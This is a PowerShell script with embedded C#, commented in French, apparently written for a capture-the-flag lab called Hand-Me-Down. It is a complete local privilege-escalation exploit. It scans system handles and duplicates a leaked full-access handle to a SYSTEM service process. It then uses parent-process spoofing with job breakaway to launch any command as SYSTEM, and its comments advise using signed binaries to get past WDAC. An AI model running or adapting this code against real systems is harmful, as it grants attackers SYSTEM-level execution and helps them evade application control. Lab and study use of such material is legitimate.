<#
Parent-process spoofing via un handle PRIVILÉGIÉ fuité dans un process qui tourne sous NOTRE user.
Cas Hand-Me-Down (THM) : un service SYSTEM relance un helper ("tray /debug") dans la session de
l'utilisateur en lui laissant un handle Full-control vers son propre svchost SYSTEM.

Pré-requis : un process (helperProc) qui tourne SOUS NOTRE user ET détient un handle Process vers un
process privilégié (svcName). PAS besoin de SeImpersonate/SeAssignPrimaryToken : parent-spoof n'exige
que PROCESS_CREATE_PROCESS (inclus dans PROCESS_ALL_ACCESS du handle fuité).

GOTCHA : un svchost de service vit dans un job object -> l'enfant spoofé est tué au démarrage.
         => CREATE_BREAKAWAY_FROM_JOB (0x01000000) obligatoire. Utiliser un binaire SIGNÉ (cmd/powershell)
         pour passer WDAC/WLDP. L'enfant naît en session 0 : OK pour de l'I/O fichier, pas pour de l'UI.

Usage :
  . .\parent_spoof_leaked_handle.ps1
  # auto : helper = process dont la cmdline matche -HelperMatch, parent privilégié = process du service -SvcName
  Invoke-LeakedHandleSpoof -HelperMatch '/debug' -HelperName 'TimberlineHealthTray.exe' -SvcName 'TimberlineDHS' -Command 'cmd.exe /c C:\Temp\sys.bat'
#>
function Invoke-LeakedHandleSpoof {
  param(
    [string]$HelperName  = 'TimberlineHealthTray.exe',  # process tournant sous notre user
    [string]$HelperMatch = '/debug',                    # filtre sur la ligne de commande (optionnel)
    [string]$SvcName     = 'TimberlineDHS',             # service dont le svchost est le parent privilégié visé
    [int]   $SvcPid      = 0,                            # ou directement le PID privilégié
    [string]$Command     = 'cmd.exe /c whoami > C:\Temp\proof.txt 2>&1'
  )
  $cs = @'
using System;
using System.Runtime.InteropServices;
public static class LHSpoof {
  const uint PROCESS_DUP_HANDLE=0x0040, DUPLICATE_SAME_ACCESS=0x2;
  const uint FLAGS=0x00080000|0x01000000|0x08000000; // EXT_SI | BREAKAWAY_FROM_JOB | NO_WINDOW
  static readonly IntPtr PARENT=(IntPtr)0x00020000;   // PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
  [DllImport("kernel32",SetLastError=true)] static extern IntPtr OpenProcess(uint a,bool i,int p);
  [DllImport("kernel32",SetLastError=true)] static extern bool DuplicateHandle(IntPtr sp,IntPtr sh,IntPtr tp,out IntPtr th,uint ac,bool i,uint o);
  [DllImport("kernel32")] static extern IntPtr GetCurrentProcess();
  [DllImport("kernel32",SetLastError=true)] static extern int GetProcessId(IntPtr h);
  [DllImport("kernel32",SetLastError=true)] static extern bool CloseHandle(IntPtr h);
  [DllImport("ntdll")] static extern int NtQuerySystemInformation(int c,IntPtr b,int l,out int r);
  [DllImport("kernel32",SetLastError=true)] static extern bool InitializeProcThreadAttributeList(IntPtr l,int c,int f,ref IntPtr s);
  [DllImport("kernel32",SetLastError=true)] static extern bool UpdateProcThreadAttribute(IntPtr l,uint f,IntPtr a,IntPtr v,IntPtr s,IntPtr p,IntPtr r);
  [DllImport("kernel32",SetLastError=true,CharSet=CharSet.Unicode)] static extern bool CreateProcess(string ap,string cl,IntPtr pa,IntPtr ta,bool i,uint f,IntPtr e,string d,ref STARTUPINFOEX si,out PROCESS_INFORMATION pi);
  [StructLayout(LayoutKind.Sequential)] struct STARTUPINFO{public int cb;public string a,b,c;public int x,y,xs,ys,xc,yc,fl,fg;public short sw,r;public IntPtr r1,si,so,se;}
  [StructLayout(LayoutKind.Sequential)] struct STARTUPINFOEX{public STARTUPINFO si;public IntPtr al;}
  [StructLayout(LayoutKind.Sequential)] struct PROCESS_INFORMATION{public IntPtr hp,ht;public int pid,tid;}
  [StructLayout(LayoutKind.Sequential)] struct HX{public IntPtr Obj,Pid,Handle;public uint Acc;public ushort Tr,Ty;public uint At,Re;}
  public static string Run(int helperPid,int svcPid,string cmd){
    IntPtr tray=OpenProcess(PROCESS_DUP_HANDLE,false,helperPid);
    if(tray==IntPtr.Zero) return "OpenProcess helper err "+Marshal.GetLastWin32Error();
    int len=0x100000,need; IntPtr buf=Marshal.AllocHGlobal(len);
    while(NtQuerySystemInformation(0x40,buf,len,out need)==unchecked((int)0xC0000004)){Marshal.FreeHGlobal(buf);len=need+0x20000;buf=Marshal.AllocHGlobal(len);}
    long n=Marshal.ReadIntPtr(buf).ToInt64(); IntPtr e=buf+IntPtr.Size*2; int sz=Marshal.SizeOf(typeof(HX)); IntPtr found=IntPtr.Zero;
    for(long i=0;i<n;i++,e=e+sz){ var h=(HX)Marshal.PtrToStructure(e,typeof(HX)); if(h.Pid.ToInt64()!=helperPid) continue;
      IntPtr dup; if(!DuplicateHandle(tray,h.Handle,GetCurrentProcess(),out dup,0,false,DUPLICATE_SAME_ACCESS)) continue;
      if(GetProcessId(dup)==svcPid){found=dup;break;} CloseHandle(dup); }
    Marshal.FreeHGlobal(buf);
    if(found==IntPtr.Zero) return "no-handle";  // ce helper ne tient pas de handle vers svcPid
    IntPtr s=IntPtr.Zero; InitializeProcThreadAttributeList(IntPtr.Zero,1,0,ref s);
    IntPtr lst=Marshal.AllocHGlobal(s); InitializeProcThreadAttributeList(lst,1,0,ref s);
    IntPtr ph=Marshal.AllocHGlobal(IntPtr.Size); Marshal.WriteIntPtr(ph,found);
    UpdateProcThreadAttribute(lst,0,PARENT,ph,(IntPtr)IntPtr.Size,IntPtr.Zero,IntPtr.Zero);
    var six=new STARTUPINFOEX(); six.si.cb=Marshal.SizeOf(typeof(STARTUPINFOEX)); six.al=lst;
    PROCESS_INFORMATION pi;
    if(!CreateProcess(null,cmd,IntPtr.Zero,IntPtr.Zero,false,FLAGS,IntPtr.Zero,null,ref six,out pi)) return "CreateProcess err "+Marshal.GetLastWin32Error();
    return "pid "+pi.pid;
  }
}
'@
  if(-not ('LHSpoof' -as [type])){ Add-Type -TypeDefinition $cs -Language CSharp }

  if($SvcPid -eq 0){ $SvcPid = [int](Get-CimInstance Win32_Service -Filter "Name='$SvcName'").ProcessId }
  $helpers = Get-CimInstance Win32_Process -Filter "Name='$HelperName'" |
             Where-Object { -not $HelperMatch -or $_.CommandLine -match [regex]::Escape($HelperMatch) } |
             Select-Object -ExpandProperty ProcessId
  Write-Host "[*] svc(priv) PID=$SvcPid  helpers=[$($helpers -join ',')]"
  foreach($h in $helpers){
    $r = [LHSpoof]::Run([int]$h,[int]$SvcPid,$Command)
    Write-Host "[*] helper $h -> $r"
    if($r -like 'pid *'){ Write-Host "[+] SYSTEM child spawned ($r)"; return $true }
  }
  Write-Host "[-] aucun helper ne tenait de handle vers le process privilégié"; return $false
}
